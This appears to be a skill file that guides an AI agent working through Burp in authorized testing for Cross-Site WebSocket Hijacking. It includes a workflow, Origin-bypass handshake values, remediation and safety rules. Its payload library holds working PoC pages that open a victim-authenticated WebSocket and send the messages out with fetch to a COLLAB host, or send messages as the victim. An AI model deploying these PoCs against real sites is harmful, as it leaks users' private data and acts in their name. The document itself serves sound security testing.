---
skill: cross-site-websocket-hijacking
name: Cross-Site WebSocket Hijacking (CSWSH) Testing
version: 1.0.0
category: client-side
severity: high
owasp: [A05:2021, A07:2021]
cwe: [CWE-346, CWE-200, CWE-352]
tags: [vapt, websocket, cswsh, cors, cross-origin]
mcp_tools: [send_http1_request, get_proxy_history, get_sitemap, set_active_editor_contents]
inputs: [target, websocket_urls, endpoints, session_cookie]
outputs: [findings.json, poc/, evidence/]
---

# Cross-Site WebSocket Hijacking (CSWSH)

## Purpose
Detect WebSocket endpoints that accept connections from arbitrary
origins — allowing a malicious page to open a WebSocket to the target
and read/write data using the victim's cookies (CSWSH).

## When to Use
- Any WebSocket endpoint.
- Chat, notifications, live updates, collaborative editing.
- Real-time dashboards.
- GraphQL subscriptions.
- Socket.IO endpoints.
- Any app using `ws://` or `wss://`.

## Preconditions & Signals
- WebSocket endpoint authenticated via cookie.
- No `Origin` header validation on handshake.
- No CSRF token on handshake.
- Session cookie `SameSite=None` (or absent) — required for browser to
  send cookies cross-origin.
- WebSocket handshake accepts arbitrary `Origin`.

## Agent Workflow
1. **Enumerate WebSocket endpoints** — search sitemap and history for
   `wss://` / `ws://` URLs, `/ws`, `/socket`, `/socket.io/`, `/graphql`,
   `/subscriptions`, `/notifications`.
2. **Capture a normal handshake** — via browser through Burp proxy
   (WebSocket tab). Note:
   - Request headers (`Cookie`, `Origin`, `Sec-WebSocket-Key`)
   - Response headers (`Sec-WebSocket-Accept`, `Set-Cookie`, custom)
   - First messages exchanged.
3. **Identify auth mechanism** — cookie, token in URL, token in query,
   token in first message, custom header.
4. **Test Origin validation** — replay handshake with modified `Origin`:
   - `Origin: https://attacker.example`
   - `Origin: null`
   - `Origin: https://target.example.evil.example`
   - `Origin: https://evil.target.example`
   - No `Origin` header (some servers accept)
   - Observe: does the server accept the handshake (101 Switching
     Protocols) and exchange data?
5. **Test cookie behavior** — with `Cookie: session=...` and
   `Origin: https://attacker.example`:
   - Does the server respond with 101?
   - Does it send data (messages)?
   - Can attacker send messages?
6. **Check SameSite** — `SameSite=Lax`/`Strict` cookies won't be sent
   with cross-origin WebSocket handshake. `SameSite=None` (or absent)
   will be sent. Confirm via browser (not just curl).
7. **Test subprotocol handling** — some servers validate only
   subprotocol, not origin.
8. **Test for token-based auth** — if auth is via URL token, capture
   it and use it directly (no need for cookie hijack).
9. **Confirm** — craft PoC HTML that opens WebSocket to the target from
   attacker origin and demonstrates data read/write.
10. **Evidence** — handshake request with malicious Origin, 101 response,
    messages exchanged, PoC HTML, data captured.

## Payload Library

**Handshake request with modified Origin**
```http
GET /ws HTTP/1.1
Host: target.example
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==
Sec-WebSocket-Version: 13
Origin: https://attacker.example
Cookie: session=<valid-session>
```
Expected safe: `403`/`401` — Origin validated.
Vulnerable: `101 Switching Protocols` — CSWSH.

**Handshake with null origin**
```http
Origin: null
```

**Handshake with no origin**
```http
(no Origin header)
```

**Handshake with subdomain origin**
```http
Origin: https://sub.target.example
Origin: https://attacker.target.example
```

**Handshake with suffix match bypass**
```http
Origin: https://target.example.evil.example
Origin: https://evil.target.example
Origin: https://target.example-evil.example
```

**Handshake with wildcard check bypass**
```http
Origin: https://attacker.example
Origin: https://attacker.example https://target.example
Origin: https://target.example@attacker.example
```

**Socket.IO handshake (polling transport)**
```http
GET /socket.io/?EIO=4&transport=polling HTTP/1.1
Origin: https://attacker.example
Cookie: session=<valid-session>
```

**Socket.IO upgrade**
```http
GET /socket.io/?EIO=4&transport=websocket HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Origin: https://attacker.example
Cookie: session=<valid-session>
```

**Socket.IO with auth token**
```http
GET /socket.io/?EIO=4&transport=polling&token=<token> HTTP/1.1
Origin: https://attacker.example
```

**GraphQL subscriptions handshake**
```http
GET /graphql HTTP/1.1
Upgrade: websocket
Connection: Upgrade
Sec-WebSocket-Protocol: graphql-ws
Origin: https://attacker.example
Cookie: session=<valid-session>
```

**PoC HTML — cross-origin WebSocket hijack (cookie-based)**
```html
<script>
  const ws = new WebSocket('wss://target.example/ws');
  ws.onopen = () => {
    ws.send(JSON.stringify({type: 'subscribe', channel: 'notifications'}));
  };
  ws.onmessage = (e) => {
    fetch('https://COLLAB/?m=' + btoa(e.data));
  };
  ws.onerror = (e) => {
    fetch('https://COLLAB/?err=' + btoa(e.message || 'error'));
  };
</script>
```
Host on `https://attacker.example`. Victim visits; browser sends cookies
to `wss://target.example/ws` with `Origin: https://attacker.example`.
If server accepts, attacker receives messages.

**PoC HTML — send messages (write)**
```html
<script>
  const ws = new WebSocket('wss://target.example/ws');
  ws.onopen = () => {
    ws.send(JSON.stringify({
      type: 'send_message',
      to: 'victim',
      content: 'attacker payload'
    }));
  };
</script>
```

**PoC HTML — Socket.IO hijack**
```html
<script src="https://target.example/socket.io/socket.io.js"></script>
<script>
  const socket = io('wss://target.example', {withCredentials: true});
  socket.on('connect', () => {
    fetch('https://COLLAB/?connected=1');
    socket.emit('subscribe', {channel: 'private'});
  });
  socket.on('message', (data) => {
    fetch('https://COLLAB/?m=' + btoa(JSON.stringify(data)));
  });
</script>
```

**PoC HTML — GraphQL subscription hijack**
```html
<script>
  const ws = new WebSocket('wss://target.example/graphql', 'graphql-ws');
  ws.onopen = () => {
    ws.send(JSON.stringify({type: 'connection_init', payload: {}}));
    ws.send(JSON.stringify({
      id: '1',
      type: 'start',
      payload: {query: 'subscription { notifications { id body } }'}
    }));
  };
  ws.onmessage = (e) => {
    fetch('https://COLLAB/?m=' + btoa(e.data));
  };
</script>
```

**PoC HTML — token-in-URL capture**
```html
<script>
  // If WS auth is via ?token=..., attacker doesn't need cookie;
  // just needs to know the token (e.g., from XSS, referer leakage,
  // or a subdomain takeover).
  const ws = new WebSocket('wss://target.example/ws?token=<LEAKED>');
</script>
```

**Testing SameSite impact**
```html
<!-- If session cookie is SameSite=Lax/Strict, browser will NOT send
     it with the cross-origin WebSocket handshake. To confirm the
     vulnerability in browser, the cookie must be SameSite=None. -->
```

**Testing with `Sec-WebSocket-Protocol`**
```http
Sec-WebSocket-Protocol: graphql-ws
```
Some servers only validate the subprotocol, not the Origin.

**Testing for origin check via Host header**
```http
Host: target.example
Origin: https://attacker.example
```
Some servers compare Origin against Host — if they compare against
`X-Forwarded-Host` and it's attacker-controlled, bypass.

**Testing CORS on WS-upgrade endpoint (fallback)**
Some servers accept the same Origin policy as HTTP. Test:
```http
OPTIONS /ws HTTP/1.1
Origin: https://attacker.example
Access-Control-Request-Method: GET
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| 101 response with `Origin: attacker.example` + cookie sent | CSWSH confirmed |
| Messages exchanged cross-origin | CSWSH confirmed |
| 401/403 on attacker origin | Origin validated (safe) |
| Cookie `SameSite=Lax`/`Strict` blocks browser test | Not exploitable in browser |
| Origin validated against allowlist | Safe |
| Token in URL required | Depends on token leakage |

## False Positives
- Handshake accepts but no messages (empty stream).
- Handshake accepts but auth fails on first message (token required).
- `SameSite=Lax`/`Strict` cookie prevents browser exploitation.
- Server validates `Origin` but accepts `null` from sandboxed iframe
  — still exploitable.
- WebSocket requires custom header (browsers can't send custom headers
  to WebSocket handshake — actually they CAN in some cases via
  `Sec-WebSocket-Protocol`).

## Burp MCP Hooks
- `get_sitemap` + `get_proxy_history` to find WebSocket URLs.
- `send_http1_request` with `Upgrade: websocket` — note: some MCPs may
  not support raw WebSocket upgrades; use Repeater for handshake
  inspection.
- `set_active_editor_contents` for capturing handshakes from Repeater.
- `send_burp_collaborator` for OOB exfil from PoC page;
  `get_burp_collaborator_interactions` to confirm.
- If MCP supports WebSocket tooling, use it; otherwise, capture via
  proxy history and replay in Repeater.

## Reporting
WebSocket endpoint, auth mechanism, handshake with modified Origin,
101 response, messages exchanged, PoC HTML, data leaked or actions
performed, impact (data disclosure, action on behalf of user),
CVSS.

## Remediation
- Validate `Origin` header on WebSocket handshake against allowlist.
- Reject handshakes with no `Origin` or `Origin: null` unless from
  sandboxed context you control.
- Require CSRF token or custom header on handshake.
- Use `SameSite=Lax`/`Strict` session cookies.
- Authenticate via short-lived token in `Sec-WebSocket-Protocol` or
  first message, not just cookie.
- Validate token on first message; reject otherwise.
- Disable `withCredentials` behavior client-side when possible.
- Use per-connection nonce/capability token.
- Log and alert on Origin mismatches.

## Safety & Rules
- Authorized scope only.
- Use test accounts for authenticated WS.
- Do not send real user messages.
- Do not exfiltrate real data — use canary tokens.
- Do not abuse OAuth/OIDC tokens discovered.
- Do not host PoC on target domain.
- Clean up test artifacts.
- Log every request.

## References
- OWASP: "Cross-Site WebSocket Hijacking"
- CWE-346 / CWE-200 / CWE-352
- PortSwigger: "Cross-site WebSocket hijacking"
- "Cross-Site WebSocket Hijacking" research (Christian Schneider)